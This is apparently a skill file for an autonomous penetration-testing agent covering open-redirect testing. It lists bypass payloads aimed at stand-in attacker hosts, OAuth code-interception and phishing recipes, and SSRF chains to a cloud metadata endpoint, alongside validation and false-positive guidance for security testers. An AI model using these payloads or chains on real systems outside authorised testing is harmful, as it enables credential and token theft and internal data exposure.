---
name: open-redirect
description: Open redirect testing for phishing pivots, OAuth token theft, and allowlist bypass
class: open_redirect
recipe: open_redirect
tier: conditional
display_name: Open Redirect (Unvalidated Redirect, Redirect Chain Abuse)
cwe:
- 601
keywords:
- open redirect
- unvalidated redirect
- redirect abuse
triggers:
- redirect
- returnurl
- next=
- url=
- goto
- target=
- '302'
- continue=
- rurl
closure: redirect targets validated against an allowlist on every accepting parameter, or the off-domain redirect is proven
---
# Open Redirect

Open redirects enable phishing, OAuth/OIDC code and token theft, and allowlist bypass in server-side fetchers that follow redirects. Treat every redirect target as untrusted: canonicalize and enforce exact allowlists per scheme, host, and path.

## Attack Surface

**Server-Driven Redirects**
- HTTP 3xx Location

**Client-Driven Redirects**
- `window.location`, meta refresh, SPA routers

**OAuth/OIDC/SAML Flows**
- `redirect_uri`, `post_logout_redirect_uri`, `RelayState`, `returnTo`/`continue`/`next`

**Multi-Hop Chains**
- Only first hop validated

## High-Value Targets

- Login/logout, password reset, SSO/OAuth flows
- Payment gateways, email links, invite/verification
- Unsubscribe, language/locale switches
- `/out` or `/r` redirectors

## Reconnaissance

### Injection Points

- Params: `redirect`, `url`, `next`, `return_to`, `returnUrl`, `continue`, `goto`, `target`, `callback`, `out`, `dest`, `back`, `to`, `r`, `u`
- OAuth/OIDC/SAML: `redirect_uri`, `post_logout_redirect_uri`, `RelayState`, `state`
- SPA: `router.push`/`replace`, `location.assign`/`href`, meta refresh, `window.open`
- Headers: `Host`, `X-Forwarded-Host`/`Proto`, `Referer`; server-side Location echo

### Parser Differentials

**Userinfo**
- `https://trusted.com@evil.com` → validators parse host as trusted.com, browser navigates to evil.com
- Variants: `trusted.com%40evil.com`, `a%40evil.com%40trusted.com`

**Backslash and Slashes**
- `https://trusted.com\evil.com`, `https://trusted.com\@evil.com`, `///evil.com`, `/\evil.com`

**Whitespace and Control**
- `http%09://evil.com`, `http%0A://evil.com`, `trusted.com%09evil.com`

**Fragment and Query**
- `trusted.com#@evil.com`, `trusted.com?//@evil.com`, `?next=//evil.com#@trusted.com`

**Unicode and IDNA**
- Punycode/IDN: `truѕted.com` (Cyrillic), `trusted.com。evil.com` (full-width dot), trailing dot

### Encoding Bypasses

- Double encoding: `%2f%2fevil.com`, `%252f%252fevil.com`
- Mixed case and scheme smuggling: `hTtPs://evil.com`, `http:evil.com`
- IP variants: decimal 2130706433, octal 0177.0.0.1, hex 0x7f.1, IPv6 `[::ffff:127.0.0.1]`
- User-controlled path bases: `/out?url=/\evil.com`

## Key Vulnerabilities

### Allowlist Evasion

> **Before any payload: the oracle is where the browser LANDS, not what the parameter accepts.**
> You must resolve each candidate with the same WHATWG URL parser the browser uses, against the
> redirect's own base, and read the resulting `origin`. A value that looks like it escapes and
> resolves back on-origin is a **false positive**, and this class produces more of them than any
> other. Measured in Chromium 159 (see `docs/research/client.md` §5 and the
> `payloads/redirect_bypass_families` table):
>
> | Candidate | Resolves to | Verdict |
> |---|---|---|
> | `//evil.example` | `https://evil.example/` | **real** — scheme-relative |
> | `/\evil.example` | `https://evil.example/` | **real** — a backslash is `/` in special URLs |
> | `https://good.example@evil.example` | host `evil.example` | **real** — userinfo, not host |
> | `https://evil.example#@good.example` | host `evil.example` | **real**, and it defeats a naive `endsWith('@good.example')` |
> | `https://good.example.evil.example` | host `good.example.evil.example` | **real** — suffix match without the dot boundary |
> | `https:evil.example` | `https://good.example/evil.example` | **NOT a finding** — stays on-origin |
>
> That last row is the one to internalise: relative-path confusion *stays on the allowed host* and
> filing it is the standard way this class gets closed as invalid. Every family below is only a
> bypass if the resolved origin is off-allowlist.

**Common Mistakes**
- Substring/regex contains checks: allows `trusted.com.evil.com`
- Wildcards: `*.trusted.com` also matches `attacker.trusted.com.evil.net`
- Missing scheme pinning: `data:`, `javascript:`, `file:`, `gopher:` accepted
- Checking the string instead of the parse: a `#` fragment (`evil#@good`) or userinfo (`evil@good`)
  makes any `includes`/`endsWith` check pass while the browser goes to `evil`
- Case/IDN drift between validator and browser; percent-encoded dots (`good%2eevil.example`) and
  ideographic full stops (`good。<wbr>evil.example`-style) normalising to a dot after validation

**Robust Validation**
- Canonicalize with a single modern URL parser (WHATWG URL) and compare the **parsed** `origin`
- Compare exact scheme, hostname (post-IDNA), and an explicit allowlist with optional exact path prefixes
- Require absolute HTTPS; reject protocol-relative `//` and unknown schemes
- Strip `\t\r\n` and reject backslashes before parsing: in special-scheme URLs a backslash is a
  path separator, so `/\evil.example` is `//evil.example`

### OAuth/OIDC/SAML

**Redirect URI Abuse**
- Using an open redirect on a trusted domain for redirect_uri enables code interception
- Weak prefix/suffix checks: `https://trusted.com` → `https://trusted.com.evil.com`
- Path traversal/canonicalization: `/oauth/../../@evil.com`
- `post_logout_redirect_uri` often less strictly validated

### Client-Side Vectors

**JavaScript Redirects**
- `location.href`/`assign`/`replace` using user input
- Meta refresh `content=0;url=USER_INPUT`
- SPA routers: `router.push(searchParams.get('next'))`

### Reverse Proxies and Gateways

- Host/X-Forwarded-* may change absolute URL construction
- CDNs that follow redirects for link checking can leak tokens when chained

### SSRF Chaining

- Server-side fetchers (web previewers, link unfurlers) follow 3xx
- Combine with an open redirect on an allowlisted domain to pivot to internal targets (169.254.169.254, localhost)

## Exploitation Scenarios

### OAuth Code Interception

1. Set redirect_uri to `https://trusted.example/out?url=https://attacker.tld/cb`
2. IdP sends code to trusted.example which redirects to attacker.tld
3. Exchange code for tokens; demonstrate account access

### Phishing Flow

1. Send link on trusted domain: `/login?next=https://attacker.tld/fake`
2. Victim authenticates; browser navigates to attacker page
3. Capture credentials/tokens via cloned UI

### Internal Evasion

1. Server-side link unfurler fetches `https://trusted.example/out?u=http://169.254.169.254/latest/meta-data`
2. Redirect follows to metadata; confirm via timing/headers

## Autonomous Metis Tool Orchestration for Open Redirect

In mature bug bounty and enterprise programs, open redirects submitted in isolation are routinely classified as Low or Informational. To achieve High/Critical impact, autonomous agents must record primitives and synthesize attack chains.

### 1. Blackboard Primitive Recording
- When an unvalidated redirect is verified in Caido:
  - Record the primitive immediately:
    ```json
    record_primitive(
      primitive_type="open_redirect",
      value="/oauth/callback?return_to=",
      source_surface="/oauth/callback",
      description="Unvalidated redirect parameter accepts external destination"
    )
    ```

### 2. Autonomous Attack Chain Synthesis
- Call `synthesize_attack_chains()` to evaluate two primary enterprise escalation pathways:
  - **SSRF Allowlist Bypass**: If a document importer, webhook validator, or PDF renderer only allows `https://target.com/*`, pass the open redirect URL `https://target.com/redirect?url=http://169.254.169.254/latest/meta-data/`. Many backend HTTP clients follow 301/302 redirects across hosts without re-applying the domain filter.
  - **OAuth Authorization Code Interception**: If an OAuth client allows subpaths or loose regex matching on `redirect_uri=https://target.com/oauth/callback*`, chain the open redirect:
    `redirect_uri=https://target.com/oauth/callback?next=https://attacker.example/log`.
    The IdP delivers the secret `code=` to the trusted redirector, which forwards the code in query params or fragment to the attacker.

### 3. Out-of-Band Callback Verification
- Set up an OAST listener via `configure_callback_endpoint(path="/redirect-check")`.
- Route the test redirect to the listener and verify receipt via `check_callback_hits(token_filter=correlation_token)`.

## Testing Methodology

1. **Inventory surfaces** - Login/logout, password reset, SSO/OAuth flows, payment gateways, email links
2. **Build test matrix** - Scheme × host × path variants and encoding/unicode forms
3. **Compare behaviors** - Server-side validation vs browser navigation results
4. **Multi-hop testing** - Trusted-domain → redirector → external
5. **Prove impact** - Credential phishing, OAuth code interception, internal egress

## Validation

1. Produce a minimal URL that navigates to an external domain via the vulnerable surface; include the full address bar capture
2. Show bypass of the stated validation (regex/allowlist) using canonicalization variants
3. Test multi-hop: prove only first hop is validated and second hop escapes constraints
4. For OAuth/SAML, demonstrate code/RelayState delivery to an attacker-controlled endpoint

## Minimum Proof

- The target's redirect endpoint returning your external URL in the `Location` header, and a browser actually landing on it — not a header observation alone
- Any impact beyond navigation (token or credential leakage, OAuth `redirect_uri` abuse): show the sensitive value arriving on the redirect destination
- An unvalidated redirect on its own is a low-severity finding — the proof bar rises with the claimed impact

## False Positives

- Redirects constrained to relative same-origin paths with robust normalization
- Exact pre-registered OAuth redirect_uri with strict verifier
- Validators using a single canonical parser and comparing post-IDNA host and scheme
- User prompts that show the exact final destination before navigating

## Impact

- Credential and token theft via phishing and OAuth/OIDC interception
- Internal data exposure when server fetchers follow redirects
- Policy bypass where allowlists are enforced only on the first hop
- Cross-application trust erosion and brand abuse

## Pro Tips

1. Always compare server-side canonicalization to real browser navigation; differences reveal bypasses
2. Try userinfo, protocol-relative, Unicode/IDN, and IP numeric variants early
3. In OAuth, prioritize `post_logout_redirect_uri` and less-discussed flows; they're often looser
4. Exercise multi-hop across distinct subdomains and paths
5. For SSRF chaining, target services known to follow redirects
6. Favor allowlists of exact origins plus optional path prefixes
7. Keep a curated suite of redirect payloads per runtime (Java, Node, Python, Go)

## Summary

Redirection is safe only when the final destination is constrained after canonicalization. Enforce exact origins, verify per hop, and treat client-provided destinations as untrusted across every stack.
